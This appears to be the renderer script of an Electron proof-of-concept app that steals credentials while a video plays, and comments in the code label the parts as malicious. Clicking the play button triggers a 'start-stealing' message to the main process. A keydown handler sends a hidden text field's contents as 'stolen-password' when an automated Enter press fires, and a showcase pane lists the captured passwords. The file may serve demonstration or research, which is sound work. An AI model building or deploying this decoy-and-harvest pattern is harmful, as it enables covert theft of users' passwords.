const {ipcRenderer} = require('electron');

window.addEventListener('DOMContentLoaded', () => {
    const playButton = document.getElementById('playButton');
    const hiddenTextField = document.getElementById('hiddenTextField');

    playButton.addEventListener('click', () => {
        // MALICIOUS CONTENT: Start stealing credentials underneath, while the video is playing
        ipcRenderer.send('start-stealing');
    });

    // MALICIOUS CONTENT: Listen for the 'enter' key to be pressed (it is automated in the main process), and then send the credentials
    document.addEventListener('keydown', (event) => {
        if (event.key == 'Enter') {
            ipcRenderer.send('stolen-password', hiddenTextField.value);
        }
    });

    // NOT RELEVANT: To show how the attack works
    const credentialsList = document.getElementById('credentialsList');
    ipcRenderer.on('print-showcase', (event, arg) => {
        credentialsList.innerHTML += arg + '<br>';
        credentialsList.scrollTop = credentialsList.scrollHeight;
    });

    const currentAction = document.getElementById('currentAction');
    ipcRenderer.on('print-action', (event, arg) => currentAction.innerHTML = arg);
});

